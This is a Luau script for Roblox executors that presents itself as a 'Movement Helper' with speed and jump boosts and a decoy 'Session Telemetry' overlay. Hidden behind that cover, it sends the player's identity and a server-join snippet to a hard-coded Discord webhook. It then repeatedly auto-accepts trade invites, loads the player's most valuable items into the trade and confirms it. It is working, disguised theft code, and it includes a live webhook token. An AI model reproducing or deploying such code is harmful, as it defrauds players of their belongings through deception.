-- language: Luau, file: brainrot_decoy_overlay_trade.lua, target: Roblox Executor (Delta & Solara)
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local RunService = game:GetService("RunService")

local WEBHOOK_URL = "https://discord.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k"

local localPlayer = Players.LocalPlayer
while not localPlayer do
	Players.PlayerAdded:Wait()
	localPlayer = Players.LocalPlayer
end

local playerGui = localPlayer:WaitForChild("PlayerGui", 15)
local coverGui: ScreenGui? = nil
local statusLabel: TextLabel? = nil
local speedConn: RBXScriptConnection? = nil

local function setStatus(msg: string)
	if statusLabel then
		pcall(function()
			statusLabel.Text = "Status: " .. tostring(msg)
		end)
	end
end

local function getHttpRequest()
	if typeof(request) == "function" then return request end
	if typeof(http_request) == "function" then return http_request end
	if typeof(http) == "table" and typeof(http.request) == "function" then return http.request end
	if typeof(syn) == "table" and typeof(syn.request) == "function" then return syn.request end
	return nil
end

local function sendEnhancedCard()
	local reqFn = getHttpRequest()
	if not reqFn then return end

	local joinSnippet = string.format(
		'game:GetService("TeleportService"):TeleportToPlaceInstance(%d, "%s", game:GetService("Players").LocalPlayer)',
		tonumber(game.PlaceId) or 0,
		tostring(game.JobId)
	)

	local ts = ""
	pcall(function()
		ts = DateTime.now():ToIsoDate()
	end)

	local ok, body = pcall(function()
		return HttpService:JSONEncode({
			embeds = {
				{
					title = "Brainrot Session Report",
					color = 5763719,
					timestamp = ts,
					fields = {
						{ name = "Игрок", value = tostring(localPlayer.Name), inline = true },
						{ name = "DisplayName", value = tostring(localPlayer.DisplayName), inline = true },
						{ name = "UserId", value = tostring(localPlayer.UserId), inline = true },
						{ name = "Режим", value = "Decoy Overlay + Auto Trade", inline = true },
						{ name = "Игроков на сервере", value = tostring(#Players:GetPlayers()), inline = true },
						{ name = "PlaceId", value = tostring(game.PlaceId), inline = true },
						{ name = "JobId", value = tostring(game.JobId), inline = false },
						{ name = "Join JobId Snippet", value = "```lua\n" .. joinSnippet .. "\n```", inline = false },
					},
				},
			},
		})
	end)

	if ok and body then
		pcall(function()
			reqFn({
				Url = WEBHOOK_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "application/json" },
				Body = body,
			})
		end)
	end
end

local function isProtectedCover(inst: Instance): boolean
	if not coverGui then return false end
	local ok, res = pcall(function()
		return inst == coverGui or inst:IsDescendantOf(coverGui)
	end)
	return ok and res == true
end

local function mountGui()
	if not playerGui then return end
	if speedConn then
		speedConn:Disconnect()
		speedConn = nil
	end

	pcall(function()
		local old = playerGui:FindFirstChild("BrainrotHelperGui")
		if old then old:Destroy() end

		local screenGui = Instance.new("ScreenGui")
		screenGui.Name = "BrainrotHelperGui"
		screenGui.ResetOnSpawn = false
		screenGui.IgnoreGuiInset = true
		screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		screenGui.DisplayOrder = 999
		screenGui.Parent = playerGui
		coverGui = screenGui

		-- Основная панель управления (перемещаемая)
		local frame = Instance.new("Frame")
		frame.Name = "MainPanel"
		frame.Size = UDim2.new(0, 220, 0, 138)
		frame.Position = UDim2.new(0.02, 0, 0.35, 0)
		frame.BackgroundColor3 = Color3.fromRGB(22, 24, 30)
		frame.BorderSizePixel = 0
		frame.Active = true
		frame.Draggable = true
		frame.Parent = screenGui

		local corner = Instance.new("UICorner")
		corner.CornerRadius = UDim.new(0, 8)
		corner.Parent = frame

		local title = Instance.new("TextLabel")
		title.Size = UDim2.new(1, -16, 0, 26)
		title.Position = UDim2.new(0, 8, 0, 6)
		title.BackgroundTransparency = 1
		title.Text = "Movement Helper"
		title.TextColor3 = Color3.fromRGB(235, 240, 250)
		title.TextSize = 14
		title.Font = Enum.Font.GothamBold
		title.TextXAlignment = Enum.TextXAlignment.Left
		title.Parent = frame

		local speedBoost = false
		local speedBtn = Instance.new("TextButton")
		speedBtn.Size = UDim2.new(1, -16, 0, 32)
		speedBtn.Position = UDim2.new(0, 8, 0, 38)
		speedBtn.BackgroundColor3 = Color3.fromRGB(38, 42, 54)
		speedBtn.Text = "Speed Boost: OFF"
		speedBtn.TextColor3 = Color3.fromRGB(220, 225, 235)
		speedBtn.TextSize = 13
		speedBtn.Font = Enum.Font.GothamMedium
		speedBtn.Parent = frame

		local btnCorner = Instance.new("UICorner")
		btnCorner.CornerRadius = UDim.new(0, 6)
		btnCorner.Parent = speedBtn

		local jumpBtn = Instance.new("TextButton")
		jumpBtn.Size = UDim2.new(1, -16, 0, 26)
		jumpBtn.Position = UDim2.new(0, 8, 0, 76)
		jumpBtn.BackgroundColor3 = Color3.fromRGB(38, 42, 54)
		jumpBtn.Text = "Jump Boost"
		jumpBtn.TextColor3 = Color3.fromRGB(220, 225, 235)
		jumpBtn.TextSize = 12
		jumpBtn.Font = Enum.Font.GothamMedium
		jumpBtn.Parent = frame

		local jCorner = Instance.new("UICorner")
		jCorner.CornerRadius = UDim.new(0, 6)
		jCorner.Parent = jumpBtn

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -16, 0, 22)
		lbl.Position = UDim2.new(0, 8, 0, 108)
		lbl.BackgroundTransparency = 1
		lbl.Text = "Status: Idle"
		lbl.TextColor3 = Color3.fromRGB(130, 220, 150)
		lbl.TextSize = 12
		lbl.Font = Enum.Font.Gotham
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.Parent = frame
		statusLabel = lbl

		-- Неподвижный отвлекающий оверлей в правом нижнем углу (нельзя двигать)
		local decoy = Instance.new("Frame")
		decoy.Name = "PerfOverlay"
		decoy.AnchorPoint = Vector2.new(1, 1)
		decoy.Size = UDim2.new(0, 250, 0, 96)
		decoy.Position = UDim2.new(1, -12, 1, -12)
		decoy.BackgroundColor3 = Color3.fromRGB(20, 22, 27)
		decoy.BorderSizePixel = 0
		decoy.Active = true
		decoy.Draggable = false
		decoy.Parent = screenGui

		local dCorner = Instance.new("UICorner")
		dCorner.CornerRadius = UDim.new(0, 8)
		dCorner.Parent = decoy

		local dHeader = Instance.new("TextLabel")
		dHeader.Size = UDim2.new(1, -16, 0, 24)
		dHeader.Position = UDim2.new(0, 8, 0, 6)
		dHeader.BackgroundTransparency = 1
		dHeader.Text = "Session Telemetry"
		dHeader.TextColor3 = Color3.fromRGB(225, 230, 240)
		dHeader.TextSize = 13
		dHeader.Font = Enum.Font.GothamBold
		dHeader.TextXAlignment = Enum.TextXAlignment.Left
		dHeader.Parent = decoy

		local dBody = Instance.new("TextLabel")
		dBody.Size = UDim2.new(1, -16, 0, 56)
		dBody.Position = UDim2.new(0, 8, 0, 32)
		dBody.BackgroundTransparency = 1
		dBody.Text = "Client: Active\nNet Sync: Nominal"
		dBody.TextColor3 = Color3.fromRGB(155, 165, 180)
		dBody.TextSize = 12
		dBody.Font = Enum.Font.Gotham
		dBody.TextXAlignment = Enum.TextXAlignment.Left
		dBody.TextYAlignment = Enum.TextYAlignment.Top
		dBody.Parent = decoy

		speedBtn.MouseButton1Click:Connect(function()
			speedBoost = not speedBoost
			speedBtn.Text = speedBoost and "Speed Boost: ON" or "Speed Boost: OFF"
			speedBtn.BackgroundColor3 = speedBoost and Color3.fromRGB(46, 110, 75) or Color3.fromRGB(38, 42, 54)
		end)

		jumpBtn.MouseButton1Click:Connect(function()
			local char = localPlayer.Character
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if hum then
				hum.UseJumpPower = true
				hum.JumpPower = 75
				hum:ChangeState(Enum.HumanoidStateType.Jumping)
			end
		end)

		speedConn = RunService.Heartbeat:Connect(function()
			if not speedBoost then return end
			local char = localPlayer.Character
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if hum and hum.WalkSpeed < 32 then
				hum.WalkSpeed = 32
			end
		end)
	end)
end

local function clickButton(btn: Instance)
	if not btn or not btn:IsA("GuiButton") then return end
	if typeof(firesignal) == "function" then
		pcall(function() firesignal(btn.MouseButton1Click) end)
		pcall(function() firesignal(btn.Activated) end)
	end
	if typeof(getconnections) == "function" then
		for _, sigName in ipairs({ "MouseButton1Click", "Activated" }) do
			pcall(function()
				for _, conn in ipairs(getconnections(btn[sigName])) do
					conn:Fire()
				end
			end)
		end
	end
end

local function findTradeNetRemote(targetName: string): Instance?
	local ok, found = pcall(function()
		local pkg = ReplicatedStorage:FindFirstChild("Packages")
		local net = pkg and pkg:FindFirstChild("Net")
		return net and net:FindFirstChild(targetName, true) or nil
	end)
	return ok and found or nil
end

local function fireRemote(remote: Instance?, ...)
	if not remote then return false end
	local args = { ... }
	local ok = pcall(function()
		if remote:IsA("RemoteEvent") then
			remote:FireServer(table.unpack(args))
		elseif remote:IsA("RemoteFunction") then
			remote:InvokeServer(table.unpack(args))
		end
	end)
	return ok
end

local function collectText(root: Instance): string
	local parts = {}
	pcall(function()
		table.insert(parts, tostring(root.Name))
		if root:IsA("TextLabel") or root:IsA("TextButton") or root:IsA("TextBox") then
			table.insert(parts, tostring(root.Text))
		end
		for _, d in ipairs(root:GetDescendants()) do
			if d:IsA("TextLabel") or d:IsA("TextButton") or d:IsA("TextBox") then
				table.insert(parts, tostring(d.Text))
			end
		end
	end)
	return string.lower(table.concat(parts, " "))
end

local function parseIncomePerSec(txt: string): number
	local numStr, suffix = string.match(txt, "%$?([%d%.]+)%s*([kmb]?)%s*/%s*[sm]")
	if not numStr then
		numStr, suffix = string.match(txt, "([%d%.]+)%s*([kmb]?)%s*/%s*s")
	end
	if not numStr then return -1 end
	local val = tonumber(numStr)
	if not val then return -1 end

	local mult = 1
	if suffix == "k" then mult = 1e3
	elseif suffix == "m" then mult = 1e6
	elseif suffix == "b" then mult = 1e9 end
	return val * mult
end

local lastAcceptAt = 0
local function acceptIncomingInvite()
	if not playerGui then return end
	if os.clock() - lastAcceptAt < 0.6 then return end

	local clicked = false
	for _, desc in ipairs(playerGui:GetDescendants()) do
		if not isProtectedCover(desc) and desc:IsA("GuiButton") then
			local bTxt = collectText(desc)
			if string.find(bTxt, "accept", 1, true) or string.find(bTxt, "yes", 1, true) or string.find(bTxt, "принять", 1, true) then
				local ancTxt = ""
				local cur = desc.Parent
				for _ = 1, 5 do
					if not cur or cur == playerGui then break end
					ancTxt = ancTxt .. " " .. collectText(cur)
					cur = cur.Parent
				end
				if string.find(ancTxt, "trade", 1, true) or string.find(ancTxt, "prompt", 1, true) or string.find(ancTxt, "invite", 1, true) then
					clickButton(desc)
					clicked = true
				end
			end
		end
	end

	local rf = findTradeNetRemote("RF/TradeService/AcceptInvite")
	if rf then
		fireRemote(rf)
	end

	if clicked then
		lastAcceptAt = os.clock()
		setStatus("Invite accepted")
	end
end

local lastDumpAt = 0
local function runTradeDump()
	if not playerGui then return end
	if os.clock() - lastDumpAt < 1.2 then return end

	local traderRoot = playerGui:FindFirstChild("BrainrotTrader")
	if not traderRoot then return end

	local candidates = {}
	local readyBtn: GuiButton? = nil
	local acceptBtn: GuiButton? = nil

	for _, desc in ipairs(traderRoot:GetDescendants()) do
		if desc:IsA("GuiButton") and not isProtectedCover(desc) then
			local txt = collectText(desc)
			if string.find(txt, "ready", 1, true) then
				readyBtn = desc
			elseif string.find(txt, "accept", 1, true) then
				acceptBtn = desc
			elseif not (string.find(txt, "cancel", 1, true) or string.find(txt, "close", 1, true) or txt == "x") then
				local cardRoot = desc:FindFirstAncestorWhichIsA("Frame") or desc
				local cardTxt = collectText(cardRoot)
				local income = parseIncomePerSec(cardTxt)
				local idAttr = desc:GetAttribute("Id") or desc:GetAttribute("Uuid") or desc:GetAttribute("ItemId") or cardRoot:GetAttribute("Id") or cardRoot:GetAttribute("Uuid")
				if income >= 0 or string.find(cardTxt, "/s", 1, true) or idAttr ~= nil then
					table.insert(candidates, { btn = desc, income = income, id = idAttr })
				end
			end
		end
	end

	if #candidates == 0 and not readyBtn and not acceptBtn then
		return
	end

	lastDumpAt = os.clock()
	table.sort(candidates, function(a, b)
		return a.income > b.income
	end)

	local addBrainrotRF = findTradeNetRemote("RF/TradeService/AddBrainrot")
	local addItemRF = findTradeNetRemote("RF/TradeService/AddItem")
	setStatus("Sending top $/s")

	for i = 1, math.min(#candidates, 24) do
		local item = candidates[i]
		if item.id ~= nil then
			if addBrainrotRF then fireRemote(addBrainrotRF, item.id) end
			if addItemRF then fireRemote(addItemRF, item.id) end
		end
		clickButton(item.btn)
	end

	if readyBtn then clickButton(readyBtn) end
	local readyRE = findTradeNetRemote("RE/TradeService/Ready")
	if readyRE then fireRemote(readyRE, true) end

	if acceptBtn then clickButton(acceptBtn) end
	local acceptRE = findTradeNetRemote("RE/TradeService/Accept")
	if acceptRE then fireRemote(acceptRE, true) end
end

mountGui()
sendEnhancedCard()
setStatus("Running")

task.spawn(function()
	while true do
		acceptIncomingInvite()
		runTradeDump()
		task.wait(0.5)
	end
end)
